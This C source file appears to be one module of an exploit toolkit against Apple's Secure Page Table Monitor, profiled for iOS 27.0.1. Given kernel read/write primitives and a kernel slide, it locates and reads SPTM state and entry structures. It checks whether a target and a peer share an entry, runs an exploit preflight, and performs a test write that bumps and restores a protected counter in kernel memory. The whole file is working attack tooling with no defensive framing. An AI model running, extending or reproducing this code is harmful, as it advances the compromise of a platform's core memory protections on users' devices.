#include "sptm_discover.h"

#include <inttypes.h>
#include <stdio.h>
#include <string.h>

static sptm_status_t sptm_discover_bind(sptm_fill_config *fill,
                                        sptm_discover_observation *obs,
                                        sptm_fill_id id, uint64_t value)
{
    sptm_status_t st = sptm_fill_set(fill, id, value);
    if (st == SPTM_OK) {
        obs->bound_mask |= SPTM_FILL_BIT(id);
    }
    return st;
}

static sptm_status_t sptm_discover_read_state(
    const sptm_profile *profile, const sptm_krw_ops *ops, uint64_t state_va,
    sptm_discover_state_view *view)
{
    sptm_status_t st;
    uint64_t addr;
    uint8_t value;

    memset(view, 0, sizeof(*view));
    view->state_va = state_va;

    st = sptm_addr_state_field(profile, state_va,
                               profile->state_map_index_offset, 1u, &addr);
    if (st != SPTM_OK) {
        return st;
    }
    st = sptm_read8(ops, addr, &value);
    if (st != SPTM_OK) {
        return st;
    }
    view->map_index = value;

    st = sptm_addr_state_field(profile, state_va,
                               SPTM_T8110_GAPF_GATE_OFFSET, 1u, &addr);
    if (st != SPTM_OK) {
        return st;
    }
    st = sptm_read8(ops, addr, &value);
    if (st != SPTM_OK) {
        return st;
    }
    view->gate = value;

    st = sptm_addr_state_field(profile, state_va,
                               SPTM_T8110_GAPF_STATE_LIFECYCLE_OFFSET, 1u,
                               &addr);
    if (st != SPTM_OK) {
        return st;
    }
    st = sptm_read8(ops, addr, &value);
    if (st != SPTM_OK) {
        return st;
    }
    view->lifecycle = value;

    st = sptm_addr_state_field(profile, state_va,
                               SPTM_T8110_GAPF_STATE_LOCK_OFFSET, 1u, &addr);
    if (st != SPTM_OK) {
        return st;
    }
    st = sptm_read8(ops, addr, &value);
    if (st != SPTM_OK) {
        return st;
    }
    view->lock = value;
    view->read_ok = true;
    return SPTM_OK;
}

static sptm_discover_observation *sptm_discover_fail(
    sptm_fill_config *fill_out, sptm_discover_observation *obs,
    sptm_status_t st)
{
    if (fill_out != NULL) {
        sptm_fill_config_init(fill_out);
    }
    if (obs != NULL) {
        obs->bound_mask = 0;
        obs->status = st;
    }
    return obs;
}

sptm_status_t sptm_discover_observe(const sptm_profile *profile,
                                    const sptm_krw_ops *ops,
                                    const sptm_discover_input *input,
                                    sptm_fill_config *fill_out,
                                    sptm_discover_observation *obs)
{
    sptm_status_t st;
    uint64_t addr;
    uint64_t tmp;
    uint32_t required_mask;

    if (obs == NULL || fill_out == NULL || input == NULL) {
        if (obs != NULL) {
            memset(obs, 0, sizeof(*obs));
            obs->status = SPTM_INVALID;
            obs->fill_report.first_bad = SPTM_FILL_COUNT;
        }
        return SPTM_INVALID;
    }
    memset(obs, 0, sizeof(*obs));
    obs->fill_report.first_bad = SPTM_FILL_COUNT;
    obs->preflight_status = SPTM_FILL_UNSET;
    sptm_fill_config_init(fill_out);
    obs->profile = profile;

    if (profile == NULL || ops == NULL || ops->kread64 == NULL) {
        return sptm_discover_fail(fill_out, obs, SPTM_INVALID)->status;
    }
    if (profile != &sptm_profile_ios_27_0_1) {
        return sptm_discover_fail(fill_out, obs, SPTM_UNSUPPORTED)->status;
    }

    if (!input->has_slide) {
        obs->blockers |= SPTM_DISCOVER_BLOCKER_SLIDE;
    }
    if (!input->has_state_va) {
        obs->blockers |= SPTM_DISCOVER_BLOCKER_STATE;
    }
    if (!input->has_peer_state_va) {
        obs->blockers |= SPTM_DISCOVER_BLOCKER_PEER;
    }
    if (input->has_slide) {
        obs->slide = input->slide;
    }
    if (obs->blockers & SPTM_DISCOVER_BLOCKER_SLIDE) {
        obs->fill_report.missing_mask |= SPTM_FILL_BIT(SPTM_FILL_SPTM_SLIDE);
    }
    if (obs->blockers & SPTM_DISCOVER_BLOCKER_STATE) {
        obs->fill_report.missing_mask |=
            SPTM_FILL_BIT(SPTM_FILL_STATE_VA);
    }
    if (obs->blockers & SPTM_DISCOVER_BLOCKER_PEER) {
        obs->fill_report.missing_mask |=
            SPTM_FILL_BIT(SPTM_FILL_PEER_STATE_VA);
    }
    if (obs->blockers &
        (SPTM_DISCOVER_BLOCKER_SLIDE | SPTM_DISCOVER_BLOCKER_STATE)) {
        /* Fail closed before any backend read: never guess a slide/state. */
        return sptm_discover_fail(fill_out, obs, SPTM_FILL_UNSET)->status;
    }
    if (input->has_peer_state_va &&
        input->peer_state_va == input->state_va) {
        return sptm_discover_fail(fill_out, obs, SPTM_INVALID)->status;
    }

    st = sptm_discover_bind(fill_out, obs, SPTM_FILL_SPTM_SLIDE,
                            input->slide);
    if (st == SPTM_OK) {
        st = sptm_discover_bind(fill_out, obs, SPTM_FILL_STATE_VA,
                                input->state_va);
    }
    if (st == SPTM_OK) {
        st = sptm_fill_validate(fill_out,
                                SPTM_FILL_BIT(SPTM_FILL_SPTM_SLIDE) |
                                    SPTM_FILL_BIT(SPTM_FILL_STATE_VA),
                                &obs->fill_report);
    }
    if (st != SPTM_OK) {
        return sptm_discover_fail(fill_out, obs, st)->status;
    }

    st = sptm_addr_map_global(profile, input->slide, &obs->map_global_va);
    if (st != SPTM_OK) {
        return sptm_discover_fail(fill_out, obs, st)->status;
    }
    st = sptm_kread64(ops, obs->map_global_va, &obs->map_ptr);
    if (st != SPTM_OK) {
        return sptm_discover_fail(fill_out, obs, st)->status;
    }
    if (obs->map_ptr == 0 || !sptm_is_kernel_va(obs->map_ptr) ||
        !sptm_is_aligned(obs->map_ptr, SPTM_KRW_ALIGNMENT)) {
        return sptm_discover_fail(fill_out, obs, SPTM_INVALID)->status;
    }
    st = sptm_discover_bind(fill_out, obs, SPTM_FILL_MAP_PTR, obs->map_ptr);
    if (st != SPTM_OK) {
        return sptm_discover_fail(fill_out, obs, st)->status;
    }

    st = sptm_discover_read_state(profile, ops, input->state_va,
                                  &obs->target);
    if (st != SPTM_OK) {
        return sptm_discover_fail(fill_out, obs, st)->status;
    }
    st = sptm_discover_bind(fill_out, obs, SPTM_FILL_MAP_INDEX,
                            obs->target.map_index);
    if (st == SPTM_OK) {
        st = sptm_discover_bind(fill_out, obs, SPTM_FILL_TARGET_STATE_GATE,
                                obs->target.gate);
    }
    if (st != SPTM_OK) {
        return sptm_discover_fail(fill_out, obs, st)->status;
    }

    st = sptm_addr_map_entry(profile, obs->map_ptr, obs->target.map_index,
                             &obs->target.entry_va);
    if (st != SPTM_OK) {
        return sptm_discover_fail(fill_out, obs, st)->status;
    }

    st = sptm_addr_add(profile->static_image_base, input->slide, &tmp);
    if (st == SPTM_OK) {
        st = sptm_addr_add(tmp, SPTM_T8110_GLOBAL_GATE_OFFSET,
                           &obs->global_gate_va);
    }
    if (st == SPTM_OK) {
        st = sptm_addr_add(tmp, SPTM_T8110_GLOBAL_COMPLETION_OFFSET,
                           &obs->global_completion_va);
    }
    if (st != SPTM_OK) {
        return sptm_discover_fail(fill_out, obs, st)->status;
    }
    st = sptm_read8(ops, obs->global_gate_va, &obs->global_gate);
    if (st == SPTM_OK) {
        st = sptm_read8(ops, obs->global_completion_va,
                        &obs->global_completion);
    }
    if (st != SPTM_OK) {
        return sptm_discover_fail(fill_out, obs, st)->status;
    }
    obs->globals_read = true;
    st = sptm_discover_bind(fill_out, obs, SPTM_FILL_GLOBAL_GATE_BYTE,
                            obs->global_gate);
    if (st == SPTM_OK) {
        st = sptm_discover_bind(fill_out, obs,
                                SPTM_FILL_GLOBAL_COMPLETION_BYTE,
                                obs->global_completion);
    }
    if (st != SPTM_OK) {
        return sptm_discover_fail(fill_out, obs, st)->status;
    }

    /* Entry fields for the target's entry (the shared entry, if shared). */
    st = sptm_kread64(ops, obs->target.entry_va, &obs->entry_key);
    if (st == SPTM_OK) {
        st = sptm_addr_entry_field(profile, obs->target.entry_va,
                                   SPTM_T8110_GAPF_ENTRY_MATCH_OFFSET, 4u,
                                   &addr);
    }
    if (st == SPTM_OK) {
        st = sptm_read32(ops, addr, &obs->entry_match);
    }
    if (st == SPTM_OK) {
        st = sptm_addr_entry_field(profile, obs->target.entry_va,
                                   SPTM_T8110_GAPF_ENTRY_MAX_OFFSET, 2u,
                                   &addr);
    }
    if (st == SPTM_OK) {
        st = sptm_read16(ops, addr, &obs->entry_max);
    }
    if (st == SPTM_OK) {
        st = sptm_addr_entry_field(profile, obs->target.entry_va,
                                   SPTM_T8110_GAPF_ENTRY_ACTIVE_OFFSET, 2u,
                                   &addr);
    }
    if (st == SPTM_OK) {
        st = sptm_read16(ops, addr, &obs->entry_active);
    }
    if (st != SPTM_OK) {
        return sptm_discover_fail(fill_out, obs, st)->status;
    }
    obs->entry_read = true;

    if (input->has_peer_state_va) {
        st = sptm_discover_bind(fill_out, obs, SPTM_FILL_PEER_STATE_VA,
                                input->peer_state_va);
        if (st == SPTM_OK) {
            st = sptm_discover_read_state(profile, ops,
                                          input->peer_state_va, &obs->peer);
        }
        if (st == SPTM_OK) {
            st = sptm_discover_bind(fill_out, obs, SPTM_FILL_PEER_MAP_INDEX,
                                    obs->peer.map_index);
        }
        if (st == SPTM_OK) {
            st = sptm_discover_bind(fill_out, obs, SPTM_FILL_PEER_STATE_GATE,
                                    obs->peer.gate);
        }
        if (st != SPTM_OK) {
            return sptm_discover_fail(fill_out, obs, st)->status;
        }
        st = sptm_addr_map_entry(profile, obs->map_ptr, obs->peer.map_index,
                                 &obs->peer.entry_va);
        if (st != SPTM_OK) {
            return sptm_discover_fail(fill_out, obs, st)->status;
        }
        obs->shared_entry =
            obs->peer.entry_va == obs->target.entry_va;
    }

    required_mask = input->has_peer_state_va ? SPTM_FILL_MASK_EXPLOIT
                                             : SPTM_FILL_MASK_READ;
    st = sptm_fill_validate(fill_out, required_mask, &obs->fill_report);
    if (st != SPTM_OK) {
        return sptm_discover_fail(fill_out, obs, st)->status;
    }

    obs->status = SPTM_OK;
    if (!input->has_peer_state_va) {
        obs->preflight_status = SPTM_FILL_UNSET;
        return SPTM_OK;
    }
    if (!obs->shared_entry) {
        /* Disjoint entries: F2 territory.  The observation itself is
         * complete; record the verdict without running preflight, whose
         * snapshot capture would reject the mismatch opaquely. */
        obs->preflight_status = SPTM_UNSUPPORTED;
        return SPTM_OK;
    }

    obs->preflight_ran = true;
    st = sptm_exploit_preflight(profile, fill_out, ops, &obs->snapshot);
    obs->preflight_status = st;
    obs->snapshot_valid = (st == SPTM_OK);
    if (st != SPTM_OK) {
        memset(&obs->snapshot, 0, sizeof(obs->snapshot));
    }
    return SPTM_OK;
}

sptm_status_t sptm_discover_write_test(const sptm_profile *profile,
                                       const sptm_krw_ops *ops,
                                       const sptm_fill_config *fill,
                                       sptm_discover_write_test_result *out)
{
    sptm_exploit_snapshot snapshot;
    sptm_status_t st;
    uint64_t active_addr;
    uint16_t readback;

    if (out == NULL) {
        return SPTM_INVALID;
    }
    memset(out, 0, sizeof(*out));
    out->status = SPTM_INVALID;
    if (profile == NULL || ops == NULL || fill == NULL) {
        return SPTM_INVALID;
    }

    st = sptm_exploit_preflight(profile, fill, ops, &snapshot);
    if (st != SPTM_OK) {
        out->status = st;
        return st;
    }
    out->original_active = snapshot.entry.active;
    if ((uint32_t)snapshot.entry.active + 1u >
        (uint32_t)snapshot.entry.max) {
        out->status = SPTM_RANGE;
        return SPTM_RANGE;
    }
    out->precondition_ok = true;

    st = sptm_addr_entry_field(profile, snapshot.entry.entry_va,
                               SPTM_T8110_GAPF_ENTRY_ACTIVE_OFFSET, 2u,
                               &active_addr);
    if (st != SPTM_OK) {
        out->status = st;
        return st;
    }

    out->written_value = (uint16_t)(snapshot.entry.active + 1u);
    out->attempted = true;
    st = sptm_write16(ops, active_addr, out->written_value);
    if (st != SPTM_OK) {
        /* Best-effort restore: a partial RMW must not be left behind. */
        (void)sptm_write16(ops, active_addr, out->original_active);
        out->status = st;
        return st;
    }

    st = sptm_read16(ops, active_addr, &readback);
    if (st == SPTM_OK) {
        out->readback_value = readback;
        out->write_readback_ok = (readback == out->written_value);
    }

    st = sptm_write16(ops, active_addr, out->original_active);
    if (st == SPTM_OK) {
        st = sptm_read16(ops, active_addr, &readback);
    }
    if (st == SPTM_OK) {
        out->restored_value = readback;
        out->restored_ok = (readback == out->original_active);
    }

    out->status = st;
    return st;
}

struct sptm_discover_json_writer {
    char *buf;
    size_t cap;
    size_t len;
    bool overflow;
};

static void sptm_discover_json_put(struct sptm_discover_json_writer *w,
                                   const char *text)
{
    size_t n = strlen(text);
    if (w->overflow) {
        return;
    }
    if (w->len + n + 1 > w->cap) {
        w->overflow = true;
        return;
    }
    memcpy(w->buf + w->len, text, n);
    w->len += n;
    w->buf[w->len] = '\0';
}

static void sptm_discover_json_state(struct sptm_discover_json_writer *w,
                                     const char *key,
                                     const sptm_discover_state_view *view)
{
    char tmp[256];
    snprintf(tmp, sizeof(tmp),
             "\"%s\":{\"state_va\":\"0x%016" PRIx64 "\","
             "\"entry_va\":\"0x%016" PRIx64 "\",\"map_index\":%u,"
             "\"gate\":%u,\"lifecycle\":%u,\"lock\":%u,\"read_ok\":%s}",
             key, view->state_va, view->entry_va,
             (unsigned)view->map_index, (unsigned)view->gate,
             (unsigned)view->lifecycle, (unsigned)view->lock,
             view->read_ok ? "true" : "false");
    sptm_discover_json_put(w, tmp);
}

sptm_status_t sptm_discover_observation_json(
    const sptm_discover_observation *obs, char *buf, size_t cap,
    size_t *out_len)
{
    struct sptm_discover_json_writer w;
    char tmp[512];

    if (obs == NULL || buf == NULL || cap == 0 || out_len == NULL) {
        return SPTM_INVALID;
    }
    w.buf = buf;
    w.cap = cap;
    w.len = 0;
    w.overflow = false;
    buf[0] = '\0';

    sptm_discover_json_put(&w, "{\"tool\":\"sptm_discover\",\"version\":1,");
    snprintf(tmp, sizeof(tmp),
             "\"profile\":\"%s\",\"status\":\"%s\","
             "\"preflight_status\":\"%s\",\"preflight_ran\":%s,"
             "\"snapshot_valid\":%s,\"blockers\":%" PRIu32 ","
             "\"bound_mask\":\"0x%08" PRIx32 "\","
             "\"slide\":\"0x%016" PRIx64 "\","
             "\"map_global_va\":\"0x%016" PRIx64 "\","
             "\"map_ptr\":\"0x%016" PRIx64 "\","
             "\"global_gate_va\":\"0x%016" PRIx64 "\","
             "\"global_completion_va\":\"0x%016" PRIx64 "\","
             "\"global_gate\":%u,\"global_completion\":%u,"
             "\"globals_read\":%s,\"shared_entry\":%s,",
             obs->profile != NULL && obs->profile->name != NULL
                 ? obs->profile->name
                 : "unknown",
             sptm_status_name(obs->status),
             sptm_status_name(obs->preflight_status),
             obs->preflight_ran ? "true" : "false",
             obs->snapshot_valid ? "true" : "false", obs->blockers,
             obs->bound_mask, obs->slide, obs->map_global_va, obs->map_ptr,
             obs->global_gate_va, obs->global_completion_va,
             (unsigned)obs->global_gate, (unsigned)obs->global_completion,
             obs->globals_read ? "true" : "false",
             obs->shared_entry ? "true" : "false");
    sptm_discover_json_put(&w, tmp);
    sptm_discover_json_state(&w, "target", &obs->target);
    sptm_discover_json_put(&w, ",");
    sptm_discover_json_state(&w, "peer", &obs->peer);
    snprintf(tmp, sizeof(tmp),
             ",\"entry\":{\"key\":\"0x%016" PRIx64 "\",\"match\":%" PRIu32 ","
             "\"max\":%u,\"active\":%u,\"read_ok\":%s}}",
             obs->entry_key, obs->entry_match, (unsigned)obs->entry_max,
             (unsigned)obs->entry_active,
             obs->entry_read ? "true" : "false");
    sptm_discover_json_put(&w, tmp);

    if (w.overflow) {
        buf[0] = '\0';
        *out_len = 0;
        return SPTM_OVERFLOW;
    }
    *out_len = w.len;
    return SPTM_OK;
}
